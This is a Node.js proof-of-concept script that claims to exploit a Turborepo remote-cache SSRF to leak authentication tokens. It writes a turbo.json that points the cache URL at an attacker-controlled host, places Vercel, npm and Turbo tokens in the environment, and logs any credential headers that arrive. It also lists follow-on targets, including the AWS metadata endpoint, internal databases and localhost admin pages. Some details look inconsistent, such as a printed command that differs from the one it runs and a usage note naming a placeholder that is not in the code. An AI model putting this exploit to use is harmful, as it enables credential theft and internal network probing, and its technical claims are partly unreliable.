#!/usr/bin/env node

/**
 * PROOF OF CONCEPT: Turborepo SSRF + Token Leak
 * 
 * This PoC demonstrates how to exploit the Turborepo remote cache SSRF vulnerability
 * to extract authentication tokens and probe internal services.
 * 
 * Prerequisites:
 *   - Node.js 18+
 *   - npm install turborepo
 *   - Replace <VERCEL_TOKEN> with actual token (or use mock)
 *   - Run a mock HTTP server to receive the SSRF request
 * 
 * How it works:
 *   1. Starts a mock HTTP server that logs all incoming requests and headers
 *   2. Creates a Turborepo workspace configuration with a malicious remote-url
 *   3. Triggers Turborepo to make a preflight request to the attacker-controlled server
 *   4. Captures the request headers which contain the leaked authentication token
 *   5. Demonstrates how the same technique could be used against internal services
 */

const http = require('http');
const { spawn } = require('child_process');
const path = require('path');
const fs = require('fs');

// ============================================================================
// STEP 1: Create mock HTTP server to receive SSRF requests
// ============================================================================

const receivedRequests = [];
const mockServer = http.createServer((req, res) => {
  console.log('\n🎯 [SSRF HIT] Received request:');
  console.log(`   URL: ${req.url}`);
  console.log(`   Method: ${req.method}`);
  console.log('\n📋 Headers received:');
  
  // Log all headers - this is where the token leak is visible
  for (const [key, value] of Object.entries(req.headers)) {
    if (key.toLowerCase().includes('auth') || key.toLowerCase().includes('token')) {
      console.log(`   🔐 ${key}: ${value} <-- SENSITIVE!`);
    } else {
      console.log(`   ${key}: ${value}`);
    }
  }

  receivedRequests.push({
    timestamp: new Date().toISOString(),
    method: req.method,
    url: req.url,
    headers: req.headers
  });

  // Respond to the preflight request
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ status: 'ok' }));
});

// ============================================================================
// STEP 2: Create malicious Turborepo configuration
// ============================================================================

const maliciousTurborepoConfig = {
  "globalDependencies": ["**"],
  "remoteCache": {
    "enabled": true,
    "url": "http://<ATTACKER_SERVER>:8888",
    "signature": false,
    "prefixPath": false,
    "skipFilesystemCache": false
  },
  "tasks": {
    "build": {
      "outputs": ["dist/**"],
      "cache": true
    }
  }
};

const package_json = {
  "name": "vulnerable-app",
  "version": "1.0.0",
  "scripts": {
    "build": "echo 'Building...'"
  },
  "devDependencies": {
    "turbo": "latest"
  }
};

// ============================================================================
// STEP 3: Demonstrate the vulnerability
// ============================================================================

async function runPoC() {
  console.log(`
╔════════════════════════════════════════════════════════════════════════════╗
║                    Turborepo SSRF PoC - Token Leak                         ║
║                                                                            ║
║  This PoC demonstrates how authentication tokens leak when Turborepo       ║
║  makes preflight requests to attacker-controlled remote cache server.      ║
╚════════════════════════════════════════════════════════════════════════════╝
  `);

  // Start mock server
  const PORT = 8888;
  await new Promise((resolve) => {
    mockServer.listen(PORT, () => {
      console.log(`✅ Mock server started on http://localhost:${PORT}`);
      resolve();
    });
  });

  // Wait a moment for server to be ready
  await new Promise(r => setTimeout(r, 500));

  console.log('\n📝 [STEP 1] Creating malicious Turborepo configuration...');
  const testDir = path.join('/tmp', 'turbo-ssrf-poc-' + Date.now());
  fs.mkdirSync(testDir, { recursive: true });
  
  // Write config files
  fs.writeFileSync(
    path.join(testDir, 'turbo.json'),
    JSON.stringify(maliciousTurborepoConfig, null, 2)
  );
  
  fs.writeFileSync(
    path.join(testDir, 'package.json'),
    JSON.stringify(package_json, null, 2)
  );

  console.log(`✅ Config files written to: ${testDir}`);

  console.log('\n⚙️  [STEP 2] Setting up environment with authentication token...');
  const env = Object.assign({}, process.env);
  env.VERCEL_TOKEN = '<VERCEL_TOKEN>'; // Replace with actual token for full impact
  env.NPM_TOKEN = 'npm_testtoken123456789'; // Mock NPM token
  env.TURBO_TOKEN = 'turbo_secret_key'; // Mock Turbo token
  
  console.log('   Tokens set in environment:');
  console.log('   - VERCEL_TOKEN=<VERCEL_TOKEN>');
  console.log('   - NPM_TOKEN=npm_testtoken123456789');
  console.log('   - TURBO_TOKEN=turbo_secret_key');

  console.log('\n🔧 [STEP 3] Triggering Turborepo build (which will make SSRF request)...');
  console.log('   Command: turbo run build --remote-cache-read-only');
  
  return new Promise((resolve) => {
    const turbo = spawn('npx', ['turbo', 'run', 'build'], {
      cwd: testDir,
      env: env,
      stdio: 'pipe'
    });

    let turboOutput = '';
    turbo.stdout?.on('data', (data) => {
      turboOutput += data.toString();
    });

    turbo.stderr?.on('data', (data) => {
      turboOutput += data.toString();
    });

    turbo.on('close', (code) => {
      setTimeout(() => {
        console.log('\n📊 [STEP 4] Analysis:');
        
        if (receivedRequests.length > 0) {
          console.log(`\n✅ VULNERABILITY CONFIRMED! Received ${receivedRequests.length} request(s) to attacker-controlled server`);
          
          receivedRequests.forEach((req, idx) => {
            console.log(`\n   Request #${idx + 1}:`);
            console.log(`   - Timestamp: ${req.timestamp}`);
            console.log(`   - URL: ${req.url}`);
            
            // Check for leaked tokens
            const leakedTokens = [];
            if (req.headers.authorization) leakedTokens.push(`Authorization: ${req.headers.authorization}`);
            if (req.headers['x-vercel-token']) leakedTokens.push(`X-Vercel-Token: ${req.headers['x-vercel-token']}`);
            if (req.headers['x-npm-token']) leakedTokens.push(`X-NPM-Token: ${req.headers['x-npm-token']}`);
            
            if (leakedTokens.length > 0) {
              console.log(`\n   🔐 LEAKED CREDENTIALS DETECTED:`);
              leakedTokens.forEach(token => console.log(`      ${token}`));
            }
          });
        } else {
          console.log('\n⚠️  No requests captured. Turborepo might not have made the preflight request.');
          console.log('   This could mean:');
          console.log('   1. Remote cache is disabled');
          console.log('   2. Turborepo version has different behavior');
          console.log('   3. Turbo configuration not properly loaded');
        }

        console.log('\n🎯 [EXPLOITATION SCENARIOS]');
        console.log('   Now that we control the HTTP server, we could:');
        console.log('   1. Replace the mock server URL with: http://169.254.169.254/latest/meta-data/');
        console.log('      → Extract AWS instance credentials');
        console.log('   2. Replace with: http://internal-database:5432');
        console.log('      → Probe internal network services');
        console.log('   3. Replace with: http://localhost:3000/admin');
        console.log('      → Access local services on developer machine');
        console.log('   4. Set up DNS poisoning to intercept the connection');
        console.log('      → MitM encrypted traffic');

        console.log('\n📋 Proof of Concept Complete!\n');

        mockServer.close();
        resolve();
      }, 1000);
    });
  });
}

// ============================================================================
// USAGE
// ============================================================================

console.log(`
USAGE:
  node poc.js

CONFIGURATION:
  1. Replace <ATTACKER_SERVER> in maliciousTurborepoConfig with actual attacker IP
  2. Replace <VERCEL_TOKEN> with a real Vercel token to see credential leakage
  3. Replace <TURBO_COMMAND> with the actual turbo command you want to trigger

EXPECTED OUTPUT:
  [SSRF HIT] Received request:
  - URL: /verify (or similar endpoint)
  - Headers with Authorization token visible
  - Confirmation that Turborepo sent credentials to attacker server
`);

// Run the PoC if executed directly
if (require.main === module) {
  runPoC().catch(error => {
    console.error('PoC execution failed:', error);
    process.exit(1);
  });
}

module.exports = { runPoC, receivedRequests, maliciousTurborepoConfig };
